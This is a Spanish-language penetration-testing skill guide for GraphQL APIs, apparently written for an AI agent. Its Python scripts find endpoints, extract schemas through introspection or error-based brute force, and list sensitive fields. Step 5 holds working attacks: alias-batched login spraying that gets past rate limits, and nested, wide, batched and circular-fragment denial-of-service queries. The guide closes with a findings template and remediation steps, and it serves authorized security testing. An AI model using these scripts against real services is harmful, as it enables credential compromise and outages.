---
name: realizacion-ataque-introspeccion-graphql
description: 'Realiza ataques de introspección de GraphQL que extraen el esquema completo
  de la API (tipos, consultas, mutaciones, suscripciones, definiciones de campos), mapean
  la superficie de ataque, prueban los límites de profundidad/complejidad de consultas
  y explotan debilidades específicas de GraphQL como ataques por lotes, fuerza bruta
  basada en alias y DoS por consultas anidadas. Úsalo para pruebas de seguridad de GraphQL,
  enumeración de esquemas o pruebas de penetración de API GraphQL.

  '
domain: cybersecurity
subdomain: api-security
tags:
- seguridad-de-api
- graphql
- introspeccion
- extraccion-de-esquema
- abuso-de-consultas
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1552.001
- T1110
---
# Realización de Ataque de Introspección en GraphQL

## Cuándo Usar

- Probar endpoints GraphQL en busca de introspección expuesta que revele el esquema completo de la API
- Mapear la superficie de ataque de una API GraphQL para identificar consultas, mutaciones y tipos sensibles
- Probar vulnerabilidades específicas de GraphQL, incluyendo abuso de profundidad de consultas, ataques por lotes y autorización a nivel de campo
- Evaluar implementaciones GraphQL donde la introspección está deshabilitada pero el esquema puede reconstruirse mediante mensajes de error
- Evaluar defensas contra el agotamiento de recursos mediante consultas GraphQL profundamente anidadas o complejas

**No usar** sin autorización por escrito. La extracción de esquemas y las pruebas de abuso de consultas pueden afectar la disponibilidad del servicio.

## Requisitos Previos

- Autorización por escrito que especifique el endpoint GraphQL y el alcance de las pruebas
- Burp Suite Professional con la extensión InQL (v6.1+) para análisis automatizado de esquemas
- Python 3.10+ con las bibliotecas `requests` y `gql`
- GraphQL Voyager o GraphQL Playground para visualización de esquemas
- Herramienta Clairvoyance para reconstrucción de esquemas cuando la introspección está deshabilitada
- Diccionarios para fuerza bruta de nombres de campos y tipos de GraphQL

> **Aviso Legal:** Esta habilidad está destinada únicamente a pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de tu propiedad o para los que no tengas permiso por escrito para probar es ilegal y puede infringir las leyes sobre delitos informáticos.

## Flujo de Trabajo

### Paso 1: Descubrimiento de Endpoints GraphQL

```python
import requests
import json

TARGET = "https://target-api.example.com"
headers = {"Content-Type": "application/json"}

# Common GraphQL endpoint paths
GRAPHQL_PATHS = [
    "/graphql", "/graphql/", "/gql", "/query",
    "/api/graphql", "/api/gql", "/api/v1/graphql",
    "/v1/graphql", "/v2/graphql",
    "/graphql/console", "/graphql/playground",
    "/graphiql", "/altair", "/explorer",
    "/graph", "/api/graph",
]

# Probe for GraphQL endpoints
for path in GRAPHQL_PATHS:
    # Test with a simple introspection query
    query = {"query": "{ __typename }"}
    try:
        resp = requests.post(f"{TARGET}{path}", headers=headers, json=query, timeout=5)
        if resp.status_code == 200 and ("data" in resp.text or "__typename" in resp.text):
            print(f"[FOUND] GraphQL endpoint: {TARGET}{path}")
            print(f"  Response: {resp.text[:200]}")
    except requests.exceptions.RequestException:
        pass

    # Also test GET method
    try:
        resp = requests.get(f"{TARGET}{path}?query={{__typename}}", timeout=5)
        if resp.status_code == 200 and ("data" in resp.text or "__typename" in resp.text):
            print(f"[FOUND] GraphQL endpoint (GET): {TARGET}{path}")
    except requests.exceptions.RequestException:
        pass
```

### Paso 2: Consulta de Introspección Completa

```python
GRAPHQL_URL = f"{TARGET}/graphql"
auth_headers = {**headers, "Authorization": "Bearer <token>"}

# Full introspection query to extract complete schema
FULL_INTROSPECTION = {
    "query": """
    query IntrospectionQuery {
      __schema {
        queryType { name }
        mutationType { name }
        subscriptionType { name }
        types {
          ...FullType
        }
        directives {
          name
          description
          locations
          args {
            ...InputValue
          }
        }
      }
    }

    fragment FullType on __Type {
      kind
      name
      description
      fields(includeDeprecated: true) {
        name
        description
        args {
          ...InputValue
        }
        type {
          ...TypeRef
        }
        isDeprecated
        deprecationReason
      }
      inputFields {
        ...InputValue
      }
      interfaces {
        ...TypeRef
      }
      enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
        deprecationReason
      }
      possibleTypes {
        ...TypeRef
      }
    }

    fragment InputValue on __InputValue {
      name
      description
      type { ...TypeRef }
      defaultValue
    }

    fragment TypeRef on __Type {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
            }
          }
        }
      }
    }
    """
}

resp = requests.post(GRAPHQL_URL, headers=auth_headers, json=FULL_INTROSPECTION)

if resp.status_code == 200:
    schema = resp.json()
    if "data" in schema and "__schema" in schema["data"]:
        print("[VULNERABLE] Full introspection enabled")
        types = schema["data"]["__schema"]["types"]

        # Categorize types
        custom_types = [t for t in types if not t["name"].startswith("__")]
        queries = schema["data"]["__schema"]["queryType"]
        mutations = schema["data"]["__schema"].get("mutationType")

        print(f"\nSchema Summary:")
        print(f"  Custom Types: {len(custom_types)}")
        print(f"  Query Type: {queries['name'] if queries else 'None'}")
        print(f"  Mutation Type: {mutations['name'] if mutations else 'None'}")

        # List all custom types and their fields
        for t in custom_types:
            if t.get("fields"):
                print(f"\n  Type: {t['name']}")
                for field in t["fields"]:
                    field_type = field["type"]["name"] or field["type"].get("ofType", {}).get("name", "")
                    print(f"    - {field['name']}: {field_type}")

        # Save schema for further analysis
        with open("graphql_schema.json", "w") as f:
            json.dump(schema, f, indent=2)
        print("\nSchema saved to graphql_schema.json")
    else:
        print("[SECURED] Introspection disabled or restricted")
        print(f"Response: {resp.text[:500]}")
else:
    print(f"Request failed: {resp.status_code}")
```

### Paso 3: Identificación de Datos Sensibles en el Esquema

```python
# Analyze the extracted schema for sensitive fields and types
SENSITIVE_INDICATORS = {
    "field_names": [
        "password", "passwordHash", "secret", "token", "apiKey", "ssn",
        "socialSecurity", "creditCard", "cardNumber", "cvv", "pin",
        "privateKey", "internalId", "salary", "bankAccount", "taxId",
        "mfaSecret", "refreshToken", "sessionId", "debugInfo"
    ],
    "type_names": [
        "Admin", "Internal", "Debug", "Secret", "Private",
        "SystemConfig", "AuditLog", "PaymentInfo", "Credential"
    ],
    "mutation_names": [
        "deleteUser", "resetPassword", "changeRole", "elevatePrivilege",
        "createAdmin", "disableMFA", "exportData", "deleteAuditLog",
        "updateConfig", "runMigration", "executeQuery"
    ]
}

if "data" in schema:
    print("\n=== Sensitive Schema Analysis ===\n")

    for t in custom_types:
        # Check type names
        for sensitive_type in SENSITIVE_INDICATORS["type_names"]:
            if sensitive_type.lower() in t["name"].lower():
                print(f"[SENSITIVE TYPE] {t['name']}")

        # Check field names
        if t.get("fields"):
            for field in t["fields"]:
                for sensitive_field in SENSITIVE_INDICATORS["field_names"]:
                    if sensitive_field.lower() in field["name"].lower():
                        print(f"[SENSITIVE FIELD] {t['name']}.{field['name']}")

    # Check mutation names
    if mutations:
        mutation_type = next((t for t in types if t["name"] == mutations["name"]), None)
        if mutation_type and mutation_type.get("fields"):
            for mutation in mutation_type["fields"]:
                for sensitive_mut in SENSITIVE_INDICATORS["mutation_names"]:
                    if sensitive_mut.lower() in mutation["name"].lower():
                        print(f"[SENSITIVE MUTATION] {mutation['name']}")
```

### Paso 4: Reconstrucción del Esquema Cuando la Introspección Está Deshabilitada

```python
# Use field suggestion errors to reconstruct the schema
def bruteforce_field(type_name, field_wordlist):
    """Use GraphQL error messages to discover valid fields."""
    discovered_fields = []

    for field_name in field_wordlist:
        query = {"query": f"{{ {type_name} {{ {field_name} }} }}"}
        resp = requests.post(GRAPHQL_URL, headers=auth_headers, json=query)
        response_text = resp.text.lower()

        # GraphQL often suggests valid field names in error messages
        if "did you mean" in response_text:
            # Extract suggestions
            import re
            suggestions = re.findall(r'"(\w+)"', resp.text)
            for s in suggestions:
                if s not in discovered_fields:
                    discovered_fields.append(s)
                    print(f"  [DISCOVERED] {type_name}.{s} (via suggestion)")

        elif resp.status_code == 200 and "errors" not in resp.json():
            discovered_fields.append(field_name)
            print(f"  [VALID] {type_name}.{field_name}")

    return discovered_fields

# Common GraphQL field names wordlist
FIELD_WORDLIST = [
    "id", "name", "email", "username", "password", "role", "token",
    "createdAt", "updatedAt", "status", "type", "description", "title",
    "firstName", "lastName", "phone", "address", "avatar", "bio",
    "isAdmin", "isActive", "permissions", "groups", "orders", "items",
    "price", "quantity", "total", "currency", "paymentMethod",
    "ssn", "dateOfBirth", "creditCard", "bankAccount", "salary",
    "apiKey", "secretKey", "refreshToken", "mfaEnabled", "lastLogin",
]

# Try to discover fields on common type names
for type_name in ["user", "users", "me", "currentUser", "admin", "order", "account"]:
    print(f"\nBrute-forcing fields on '{type_name}':")
    fields = bruteforce_field(type_name, FIELD_WORDLIST)
```

### Paso 5: Técnicas de Ataque a GraphQL

```python
# Attack 1: Alias-based batching for brute force (bypasses rate limiting)
def alias_brute_force_login(usernames, password="Password123"):
    """Use GraphQL aliases to send multiple login attempts in one request."""
    aliases = []
    for i, username in enumerate(usernames[:100]):  # Max 100 per batch
        aliases.append(f"""
        attempt_{i}: login(username: "{username}", password: "{password}") {{
            token
            user {{ id email }}
        }}
        """)

    query = {"query": "mutation { " + " ".join(aliases) + " }"}
    resp = requests.post(GRAPHQL_URL, headers=headers, json=query)
    if resp.status_code == 200:
        data = resp.json().get("data", {})
        for key, value in data.items():
            if value and value.get("token"):
                print(f"[SUCCESS] {key}: token obtained")
    return resp

# Attack 2: Query depth attack (DoS)
def generate_deep_query(depth=50):
    """Generate a deeply nested query to test depth limits."""
    query = "{ users { friends " * depth
    query += "{ id name }" + " } " * depth + " }"
    return {"query": query}

deep_query = generate_deep_query(20)
resp = requests.post(GRAPHQL_URL, headers=auth_headers, json=deep_query)
print(f"Depth 20 query: {resp.status_code}")
if resp.status_code == 200 and "errors" not in resp.json():
    print("[VULNERABLE] No query depth limit enforced")

# Attack 3: Field duplication attack (resource exhaustion)
def generate_wide_query(width=1000):
    """Repeat expensive fields many times using aliases."""
    fields = " ".join([f"field_{i}: users {{ id email name role }}" for i in range(width)])
    return {"query": "{ " + fields + " }"}

wide_query = generate_wide_query(500)
resp = requests.post(GRAPHQL_URL, headers=auth_headers, json=wide_query)
print(f"Width 500 query: {resp.status_code}")

# Attack 4: Batched queries
batch_queries = [
    {"query": "{ users { id email } }"},
    {"query": "{ orders { id total } }"},
    {"query": "{ admin { settings } }"},
] * 100  # 300 queries in one request

resp = requests.post(GRAPHQL_URL, headers=auth_headers, json=batch_queries)
print(f"Batch 300 queries: {resp.status_code}")

# Attack 5: Circular fragment (DoS)
circular_query = {
    "query": """
    query {
      users {
        ...UserFields
      }
    }
    fragment UserFields on User {
      friends {
        ...UserFields
      }
    }
    """
}
resp = requests.post(GRAPHQL_URL, headers=auth_headers, json=circular_query)
print(f"Circular fragment: {resp.status_code}")
```

### Paso 6: Pruebas de Autorización a Nivel de Campo

```python
# Test if different user roles can access the same fields
user_token = "Bearer <regular_user_token>"
admin_token_val = "Bearer <admin_token>"

# Query sensitive fields as regular user
sensitive_queries = [
    {
        "name": "User PII fields",
        "query": '{ users { id email ssn dateOfBirth salary internalNotes } }'
    },
    {
        "name": "Admin mutations",
        "query": 'mutation { deleteUser(id: "1002") { success } }'
    },
    {
        "name": "System config",
        "query": '{ systemConfig { databaseUrl secretKey apiKeys } }'
    },
    {
        "name": "Audit logs",
        "query": '{ auditLogs { action userId ipAddress timestamp } }'
    },
]

for sq in sensitive_queries:
    # Test as regular user
    resp_user = requests.post(GRAPHQL_URL,
        headers={**headers, "Authorization": user_token},
        json={"query": sq["query"]})

    # Test as admin
    resp_admin = requests.post(GRAPHQL_URL,
        headers={**headers, "Authorization": admin_token_val},
        json={"query": sq["query"]})

    user_ok = resp_user.status_code == 200 and "errors" not in resp_user.json()
    admin_ok = resp_admin.status_code == 200 and "errors" not in resp_admin.json()

    if user_ok and admin_ok:
        print(f"[BFLA] {sq['name']}: Both user and admin can access")
    elif user_ok and not admin_ok:
        print(f"[ANOMALY] {sq['name']}: User can access but admin cannot")
    elif not user_ok and admin_ok:
        print(f"[SECURE] {sq['name']}: Only admin can access")
    else:
        print(f"[BLOCKED] {sq['name']}: Neither can access")
```

## Conceptos Clave

| Término | Definición |
|---------|------------|
| **Introspección de GraphQL** | Capacidad integrada para consultar la definición del esquema, exponiendo todos los tipos, campos, consultas, mutaciones y suscripciones disponibles en la API |
| **Ataque de Profundidad de Consulta** | Envío de consultas profundamente anidadas que provocan ejecución exponencial de resolvers, consumiendo recursos del servidor y pudiendo causar DoS |
| **Procesamiento por Lotes Basado en Alias** | Uso de alias de GraphQL para ejecutar múltiples operaciones en una sola solicitud, omitiendo límites de frecuencia por solicitud |
| **Reconstrucción de Esquema** | Reconstrucción del esquema GraphQL cuando la introspección está deshabilitada mediante el análisis de mensajes de error y sugerencias de campos |
| **Autorización a Nivel de Campo** | Control de acceso a campos individuales dentro de un tipo GraphQL según el rol o permisos del usuario autenticado |
| **Análisis de Complejidad de Consulta** | Cálculo del costo computacional de una consulta GraphQL antes de su ejecución para aplicar límites de recursos |

## Herramientas y Sistemas

- **InQL (Extensión de Burp Suite)**: Introspección automatizada de GraphQL, análisis de esquemas y generación de ataques con soporte para fuerza bruta de esquemas
- **Clairvoyance**: Herramienta de reconstrucción de esquemas que funciona incluso cuando la introspección está deshabilitada, usando descubrimiento de campos basado en errores
- **GraphQL Voyager**: Explorador visual de esquemas que genera diagramas interactivos a partir de resultados de introspección
- **Altair GraphQL Client**: IDE GraphQL completo para elaborar y probar consultas con soporte de autenticación
- **graphql-cop**: Auditor de seguridad GraphQL que prueba configuraciones erróneas comunes, incluyendo introspección, sugerencias de campos y límites de consulta

## Escenarios Comunes

### Escenario: Evaluación de Seguridad de API GraphQL de Comercio Electrónico

**Contexto**: Una plataforma de comercio electrónico migró de REST a GraphQL. El endpoint GraphQL atiende a los frontends web y móviles. La introspección se dejó habilitada durante el desarrollo y no se deshabilitó para producción.

**Enfoque**:
1. Ejecutar consulta de introspección completa contra el endpoint `/graphql`: se extrae el esquema completo con 45 tipos, 120 consultas y 38 mutaciones
2. Identificar tipos sensibles: `AdminUser`, `PaymentInfo`, `InternalConfig`, `AuditLog`
3. Descubrir que el tipo `User` expone los campos `passwordHash`, `mfaSecret` y `lastLoginIp`
4. Encontrar mutaciones de administrador accesibles para usuarios regulares: `deleteUser`, `updateRole`, `exportAllOrders`
5. Probar profundidad de consulta: no hay límite aplicado; una consulta anidada de 50 niveles se ejecuta con éxito y tarda 45 segundos
6. Probar procesamiento por lotes con alias: 1000 intentos de inicio de sesión en una sola solicitud omiten la limitación de frecuencia
7. Probar consultas por lotes: se acepta un arreglo de 500 consultas sin límite
8. El esquema revela el tipo interno `InternalConfig` con los campos `databaseConnectionString` y `stripeSecretKey`

**Errores Comunes**:
- Asumir que la introspección es la única forma de descubrir el esquema (los mensajes de error y las sugerencias de campos revelan información incluso cuando la introspección está deshabilitada)
- No probar mutaciones, que suelen tener una autorización más débil que las consultas
- Pasar por alto endpoints de suscripción que pueden exponer flujos de datos en tiempo real sin autenticación
- No probar límites de complejidad de consultas con cargas útiles realistas que disparen operaciones costosas en la base de datos
- Ignorar que GraphQL sobre WebSocket (suscripciones) puede tener diferentes requisitos de autenticación

## Formato de Salida

```
## Finding: GraphQL Introspection Enabled with Sensitive Schema Exposure

**ID**: API-GQL-001
**Severity**: High (CVSS 7.5)
**Affected Endpoint**: POST /graphql
**Tools Used**: InQL, Clairvoyance, custom Python scripts

**Description**:
The GraphQL endpoint has introspection enabled in production, exposing
the complete API schema including 45 types, 120 queries, and 38 mutations.
The schema reveals sensitive internal types (AdminUser, PaymentInfo,
InternalConfig) and exposes fields containing password hashes, MFA secrets,
and database connection strings. No query depth or complexity limits are
enforced, enabling denial-of-service through nested queries.

**Schema Highlights**:
- User.passwordHash: bcrypt hash exposed
- User.mfaSecret: TOTP secret exposed (allows MFA bypass)
- InternalConfig.databaseConnectionString: Production DB credentials
- InternalConfig.stripeSecretKey: Payment processing API key
- 12 admin mutations accessible to regular users

**Impact**:
An attacker can extract the complete API schema, identify sensitive
fields, access password hashes and MFA secrets for any user, retrieve
production database credentials, and execute admin-only mutations.

**Remediation**:
1. Disable introspection in production: set introspection to false in the GraphQL server config
2. Implement field-level authorization using GraphQL directives (@auth, @hasRole)
3. Remove sensitive fields from the schema or restrict them with authorization middleware
4. Implement query depth limiting (max 10 levels) and complexity scoring
5. Disable field suggestions in error messages to prevent schema reconstruction
6. Rate limit GraphQL requests per query, not just per HTTP request
```
